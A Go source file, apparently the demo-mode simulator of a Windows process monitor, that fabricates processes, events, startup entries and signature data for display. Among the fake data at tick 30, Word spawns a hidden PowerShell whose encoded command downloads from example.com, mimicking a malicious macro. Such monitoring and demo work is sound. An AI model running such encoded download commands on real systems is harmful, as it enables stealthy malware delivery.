package main

import (
	"fmt"
	"math"
	"math/rand"
	"strings"
	"sync"
	"time"
)

// Sim ist eine Plattform mit erfundenen Daten: für den Demo-Modus
// (ProcessWatch.exe --demo) und zum Testen der Oberfläche.
type Sim struct {
	mu      sync.Mutex
	rnd     *rand.Rand
	t       int
	base    int64
	ps      []*simProc
	evs     []ProcEvent
	auto    bool
	entries []StartEntry
	next    uint32
	lastT   time.Time
}

type simProc struct {
	pid, ppid uint32
	path      string
	cmd       string
	cpu, mem  float64 // Prozent, MB
	start     int64
	total     uint64
	rb, wb    uint64
	io        float64
	title     string
	svc       []string
	gpu       float64
	vram      float64
	stopped   bool
	dead      bool
	hung      bool
	until     int
	exit      uint32
	elev      bool
}

type simFile struct {
	desc, company string
	signed        int
}

const (
	ms = "Microsoft Corporation"
	pf = `C:\Program Files\`
	s3 = `C:\Windows\System32\`
	du = `C:\Users\Demo\`
)

var simFiles = map[string]simFile{
	pf + `Mozilla Firefox\firefox.exe`: {"Firefox", "Mozilla Corporation", 1}, du + `AppData\Roaming\Spotify\Spotify.exe`: {"Spotify", "Spotify AB", 1},
	`C:\Program Files (x86)\Steam\steam.exe`: {"Steam", "Valve Corporation", 1}, pf + `Microsoft VS Code\Code.exe`: {"Visual Studio Code", ms, 1},
	pf + `Microsoft OneDrive\OneDrive.exe`: {"Microsoft OneDrive", ms, 1}, pf + `Microsoft Office\root\Office16\WINWORD.EXE`: {"Microsoft Word", ms, 1},
	pf + `Adobe\Adobe Lightroom Classic\Lightroom.exe`: {"Adobe Lightroom Classic", "Adobe Inc.", 1}, pf + `Blender Foundation\Blender\blender.exe`: {"Blender", "Blender Foundation", 1},
	du + `AppData\Local\Programs\Ollama\ollama.exe`: {"Ollama", "Ollama Inc.", 1}, pf + `Python313\python.exe`: {"Python", "Python Software Foundation", 1}, pf + `Git\cmd\git.exe`: {"Git for Windows", "The Git Development Community", 1},
	`C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe`: {"Antimalware Service Executable", ms, 1}, s3 + `SearchIndexer.exe`: {"Microsoft Windows Search Indexer", ms, 1},
	s3 + `svchost.exe`: {"Host Process for Windows Services", ms, 1}, s3 + `services.exe`: {"Services and Controller app", ms, 1}, s3 + `wininit.exe`: {"Windows Start-Up Application", ms, 1},
	s3 + `lsass.exe`: {"Local Security Authority Process", ms, 1}, s3 + `csrss.exe`: {"Client Server Runtime Process", ms, 1}, s3 + `dwm.exe`: {"Desktop Window Manager", ms, 1}, `C:\Windows\explorer.exe`: {"Windows Explorer", ms, 1},
	s3 + `conhost.exe`: {"Console Window Host", ms, 1}, s3 + `cmd.exe`: {"Windows Command Processor", ms, 1}, s3 + `WindowsPowerShell\v1.0\powershell.exe`: {"Windows PowerShell", ms, 1},
	pf + `NVIDIA Corporation\Display\nvcontainer.exe`: {"NVIDIA Container", "NVIDIA Corporation", 1}, `D:\DEV\Garden_Pump\build\flash_tool.exe`: {"", "", 2},
	du + `AppData\Local\Temp\7zS4A\helper_x64.exe`: {"", "", 2}, du + `Downloads\invoice_viewer.exe`: {"", "", 2}, du + `Downloads\photo_tool_setup.exe`: {"Photo Tool Setup", "", 2},
}

func NewSim() *Sim {
	s := &Sim{rnd: rand.New(rand.NewSource(7)), next: 20000, lastT: time.Now()}
	now := toFt(time.Now())
	add := func(pid, ppid uint32, path, cmd string, cpu, mem, io float64, ago int64) *simProc {
		p := &simProc{pid: pid, ppid: ppid, path: path, cmd: `"` + path + `"` + cmd, cpu: cpu, mem: mem, io: io, start: now - ago*1e7 + int64(pid)}
		p.total = uint64(cpu * float64(ago) * 5e5)
		s.ps = append(s.ps, p)
		return p
	}
	const day = 30000
	s.ps = append(s.ps, &simProc{pid: 4, cpu: .6, mem: 2, io: 40000, start: 0})
	add(610, 500, s3+"csrss.exe", "", .1, 3, 0, day)
	add(700, 500, s3+"wininit.exe", "", 0, 2, 0, day)
	add(780, 700, s3+"services.exe", "", .2, 7, 0, day-1)
	add(800, 700, s3+"lsass.exe", "", .1, 14, 0, day-1)
	for i, n := range []string{"DHCP Client", "Windows Audio", "Windows Update", "SysMain", "Task Scheduler", "DNS Client", "Windows Event Log", "Print Spooler"} {
		add(1400+uint32(i)*20, 780, s3+"svchost.exe", " -k netsvcs -p", .1, 8+float64(i*3), 3000, day-5).svc = []string{n}
	}
	add(2210, 780, s3+"SearchIndexer.exe", " /Embedding", .3, 48, 200000, day-20).svc = []string{"Windows Search"}
	add(3380, 780, `C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe`, "", 1.2, 260, 900000, day-20).svc = []string{"Microsoft Defender Antivirus Service"}
	add(3500, 780, pf+`NVIDIA Corporation\Display\nvcontainer.exe`, " -s NVDisplay.ContainerLocalSystem", .1, 32, 0, day-20).svc = []string{"NVIDIA Display Container LS"}
	add(1180, 690, s3+"dwm.exe", "", 1.4, 90, 0, day-10).gpu = 6
	add(5012, 4900, `C:\Windows\explorer.exe`, "", .4, 140, 8000, day-60).title = "Downloads"
	ff := add(4120, 5012, pf+`Mozilla Firefox\firefox.exe`, "", 2.2, 540, 300000, 7300)
	ff.title, ff.gpu, ff.vram = "Garden planning · Mozilla Firefox", 4, 320
	for i := 0; i < 7; i++ {
		add(4130+uint32(i)*4, 4120, pf+`Mozilla Firefox\firefox.exe`, ` -contentproc -isForBrowser 1 {4120} tab`, .3, 120+float64(i*45), 0, 7000-int64(i)*600)
	}
	add(4170, 4120, pf+`Mozilla Firefox\firefox.exe`, ` -contentproc -parentBuildID 1 {4120} gpu`, .6, 180, 0, 7290)
	add(5212, 5012, du+`AppData\Roaming\Spotify\Spotify.exe`, "", .8, 210, 60000, 5200).title = "Spotify"
	add(5216, 5212, du+`AppData\Roaming\Spotify\Spotify.exe`, " --type=renderer --lang=en", .5, 160, 0, 5190)
	add(5220, 5212, du+`AppData\Roaming\Spotify\Spotify.exe`, " --type=gpu-process", .2, 90, 0, 5190)
	add(6604, 5012, `C:\Program Files (x86)\Steam\steam.exe`, " -silent", .7, 180, 4e6, 29000)
	vs := add(8044, 5012, pf+`Microsoft VS Code\Code.exe`, ` D:\DEV\Garden_Pump`, 1.1, 260, 20000, 4100)
	vs.title = "main.ino - Garden_Pump - Visual Studio Code"
	add(8050, 8044, pf+`Microsoft VS Code\Code.exe`, " --type=renderer", 1.5, 420, 0, 4090)
	add(8054, 8044, pf+`Microsoft VS Code\Code.exe`, " --type=utility --utility-sub-type=node.mojom.NodeService", .8, 310, 0, 4090)
	add(8060, 8054, s3+`WindowsPowerShell\v1.0\powershell.exe`, " -NoExit -ExecutionPolicy Bypass -File shellIntegration.ps1", 0, 70, 0, 4000)
	tr := add(8100, 8060, pf+`Python313\python.exe`, ` train.py --model pump --token abc123`, 11, 3400, 9e6, 1500)
	tr.gpu, tr.vram = 72, 6900
	add(9032, 5012, pf+`Microsoft OneDrive\OneDrive.exe`, " /background", .3, 95, 90000, 29900)
	add(7300, 5012, pf+`Microsoft Office\root\Office16\WINWORD.EXE`, ` "C:\Users\Demo\Documents\Insurance claim.docx"`, .4, 230, 6000, 2600).title = "Insurance claim - Word"
	lr := add(7410, 5012, pf+`Adobe\Adobe Lightroom Classic\Lightroom.exe`, "", 6, 2100, 1.2e7, 1900)
	lr.title, lr.gpu, lr.vram = "Norway 2026 - Lightroom Classic", 11, 1400
	ol := add(6900, 5012, du+`AppData\Local\Programs\Ollama\ollama.exe`, " serve", .1, 60, 0, 28000)
	_ = ol
	ru := add(6920, 6900, du+`AppData\Local\Programs\Ollama\ollama.exe`, " runner --model gemma --port 50112", 4, 1800, 0, 900)
	ru.gpu, ru.vram = 18, 5200
	add(9900, 9890, du+`AppData\Local\Temp\7zS4A\helper_x64.exe`, " -q", .3, 24, 10000, 300)
	s.entries = []StartEntry{
		{"u|OneDrive", "Microsoft OneDrive", `"C:\Program Files\Microsoft OneDrive\OneDrive.exe" /background`, pf + `Microsoft OneDrive\OneDrive.exe`, "your account", true, 1, ms},
		{"u|Steam", "Steam", `"C:\Program Files (x86)\Steam\steam.exe" -silent`, `C:\Program Files (x86)\Steam\steam.exe`, "your account", true, 1, "Valve Corporation"},
		{"u|Spotify", "Spotify", du + `AppData\Roaming\Spotify\Spotify.exe --autostart`, du + `AppData\Roaming\Spotify\Spotify.exe`, "your account", false, 1, "Spotify AB"},
		{"m|SecurityHealth", "Windows Security notification icon", s3 + "SecurityHealthSystray.exe", s3 + "SecurityHealthSystray.exe", "all users", true, 1, ms},
		{"f|Pump.lnk", "Pump", `D:\DEV\Garden_Pump\build\flash_tool.exe`, `D:\DEV\Garden_Pump\build\flash_tool.exe`, "your startup folder", true, 2, ""},
	}
	return s
}

func (s *Sim) Info() map[string]any {
	return map[string]any{"admin": true, "events": true, "demo": true, "host": "DEMO-PC", "home": `C:\Users\Demo`, "cores": 16}
}
func (s *Sim) Start() []string { return nil }
func (s *Sim) Stop()           {}
func (s *Sim) Lost() uint64    { return 0 }

func (s *Sim) spawn(ppid uint32, path, cmd string, cpu, mem float64, secs int, exit uint32) *simProc {
	s.next += 4
	p := &simProc{pid: s.next, ppid: ppid, path: path, cmd: `"` + path + `"` + cmd, cpu: cpu, mem: mem, start: toFt(time.Now()), until: s.t + secs, exit: exit}
	if secs <= 0 {
		p.until = 0
	}
	if secs == 1 { // so kurz, dass keine Momentaufnahme ihn sieht
		s.evs = append(s.evs, ProcEvent{Kind: evStart, PID: p.pid, PPID: ppid, Start: p.start, Time: p.start, Path: path},
			ProcEvent{Kind: evCmd, PID: p.pid, PPID: ppid, Time: p.start, Cmd: p.cmd, User: "Demo"}, ProcEvent{Kind: evStop, PID: p.pid, Start: p.start, Time: p.start + 4e6, Exit: exit})
		return p
	}
	s.ps = append(s.ps, p)
	s.evs = append(s.evs, ProcEvent{Kind: evStart, PID: p.pid, PPID: ppid, Start: p.start, Time: p.start, Path: path})
	return p
}

func (s *Sim) step() {
	now := time.Now()
	dt := now.Sub(s.lastT).Seconds()
	if dt < .9 {
		return
	}
	s.lastT = now
	s.t++
	t, r := s.t, s.rnd
	for _, p := range s.ps {
		if p.dead {
			continue
		}
		if p.until > 0 && t >= p.until && !p.stopped {
			p.dead = true
			s.evs = append(s.evs, ProcEvent{Kind: evStop, PID: p.pid, Start: p.start, Time: toFt(now), Exit: p.exit})
			continue
		}
		if p.stopped {
			continue
		}
		k := .6 + .5*math.Sin(float64(t)/9+float64(p.pid)) + r.Float64()*.6
		p.total += uint64(max(0, p.cpu*k) / 100 * dt * 16 * 1e7)
		p.rb += uint64(p.io * k * dt * .7)
		p.wb += uint64(p.io * k * dt * .3)
	}
	git := pf + `Git\cmd\git.exe`
	if t%6 == 3 {
		s.spawn(8054, git, " status -z -uall", 0, 0, 1, 0)
	}
	if t%25 == 8 {
		s.spawn(8060, `D:\DEV\Garden_Pump\build\flash_tool.exe`, " --port COM4 --verify", 2, 18, 7, 0)
	}
	if t%70 == 20 {
		s.spawn(8060, `D:\DEV\Garden_Pump\build\flash_tool.exe`, " --port COM9", 2, 18, 4, 0xC0000005)
	}
	switch t {
	case 14:
		b := s.spawn(5012, pf+`Blender Foundation\Blender\blender.exe`, ` "D:\3D\pump_housing.blend"`, 9, 900, 0, 0)
		b.title, b.gpu, b.vram = "pump_housing.blend - Blender", 22, 1100
	case 30:
		s.spawn(7300, s3+`WindowsPowerShell\v1.0\powershell.exe`, " -w hidden -EncodedCommand "+psEncode("Invoke-WebRequest https://example.com/update.zip"), .5, 60, 12, 0)
	case 45, 400:
		p := s.spawn(4120, du+`Downloads\photo_tool_setup.exe`, "", 3, 85, 0, 0)
		p.title = "Photo Tool Setup"
	}
	for _, p := range s.ps {
		if strings.HasSuffix(p.path, "Lightroom.exe") {
			p.hung = t%90 > 60 && t%90 < 75
		}
	}
}

func psEncode(c string) string {
	b := make([]byte, 0, len(c)*2)
	for _, x := range c {
		b = append(b, byte(x), 0)
	}
	return b64(b)
}

func (s *Sim) Snapshot() (out []Snap) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.step()
	for _, p := range s.ps {
		if p.dead {
			continue
		}
		out = append(out, Snap{PID: p.pid, PPID: p.ppid, Start: p.start, Name: baseName(p.path), CPU: p.total, Mem: uint64(p.mem * 1e6), Commit: uint64(p.mem * 1.2e6), RB: p.rb, WB: p.wb, Threads: 4 + p.pid%40, Handles: 100 + p.pid%900, Session: 1, Frozen: p.stopped})
	}
	return
}

func (s *Sim) Load() SysLoad {
	s.mu.Lock()
	defer s.mu.Unlock()
	l := SysLoad{MemTotal: 34_200_000_000, CommitTotal: 45_000_000_000, MemUsed: 5e9}
	for _, p := range s.ps {
		if !p.dead {
			l.MemUsed += uint64(p.mem * 1e6)
			if !p.stopped {
				l.CPU += p.cpu * (.8 + .3*math.Sin(float64(s.t)/9+float64(p.pid)))
			}
		}
	}
	l.CommitUsed = l.MemUsed * 13 / 10
	for i := 0; i < 16; i++ {
		l.Cores = append(l.Cores, r1(min(100, max(0, l.CPU*(.5+s.rnd.Float64())))))
	}
	return l
}

func (s *Sim) Events() []ProcEvent {
	s.mu.Lock()
	defer s.mu.Unlock()
	l := s.evs
	s.evs = nil
	return l
}

func (s *Sim) Windows() map[uint32]Window {
	s.mu.Lock()
	defer s.mu.Unlock()
	m := map[uint32]Window{}
	for _, p := range s.ps {
		if p.title != "" && !p.dead {
			m[p.pid] = Window{p.title, p.hung}
		}
	}
	return m
}

func (s *Sim) Gpus() (map[uint32]Gpu, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	m := map[uint32]Gpu{}
	for _, p := range s.ps {
		if p.gpu > 0 && !p.dead && !p.stopped {
			m[p.pid] = Gpu{p.gpu * (.8 + s.rnd.Float64()*.3), uint64(p.vram * 1e6)}
		}
	}
	return m, true
}

func (s *Sim) find(pid uint32, start int64) *simProc {
	for _, p := range s.ps {
		if p.pid == pid && p.start == start && !p.dead {
			return p
		}
	}
	return nil
}

func (s *Sim) Meta(pid uint32, start int64) Meta {
	s.mu.Lock()
	defer s.mu.Unlock()
	p := s.find(pid, start)
	if p == nil || p.path == "" {
		return Meta{}
	}
	u := "Demo"
	if p.svc != nil || inWindows(p.path) && p.pid < 2000 {
		u = "SYSTEM"
	}
	return Meta{Path: p.path, Cmd: p.cmd, User: u, Elevated: u == "SYSTEM", Services: p.svc}
}

func (s *Sim) File(path string) FileInfo {
	time.Sleep(20 * time.Millisecond)
	f := simFiles[path]
	return FileInfo{Desc: f.desc, Company: f.company, Signed: f.signed}
}

func (s *Sim) Modules(uint32, int64) ([]string, error) {
	return []string{`C:\Windows\System32\ntdll.dll`, `C:\Windows\System32\kernel32.dll`, pf + `Common Files\Demo\plugin.dll`}, nil
}

func (s *Sim) Kill(pid uint32, start int64) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	p := s.find(pid, start)
	if p == nil {
		return fmt.Errorf("The process has already ended")
	}
	p.dead = true
	s.evs = append(s.evs, ProcEvent{Kind: evStop, PID: pid, Start: start, Time: toFt(time.Now()), Exit: 1})
	return nil
}

func (s *Sim) Suspend(pid uint32, start int64, on bool) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	p := s.find(pid, start)
	if p == nil {
		return fmt.Errorf("The process has already ended")
	}
	p.stopped = on
	return nil
}
func (s *Sim) Priority(uint32, int64, string) error { return nil }
func (s *Sim) OpenPath(string) error                { return nil }
func (s *Sim) StartEntries() []StartEntry {
	s.mu.Lock()
	defer s.mu.Unlock()
	return append([]StartEntry{}, s.entries...)
}
func (s *Sim) SetStartEntry(id string, on bool) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	for i := range s.entries {
		if s.entries[i].ID == id {
			s.entries[i].On = on
		}
	}
	return nil
}
func (s *Sim) Autostart() bool            { return s.auto }
func (s *Sim) SetAutostart(on bool) error { s.auto = on; return nil }
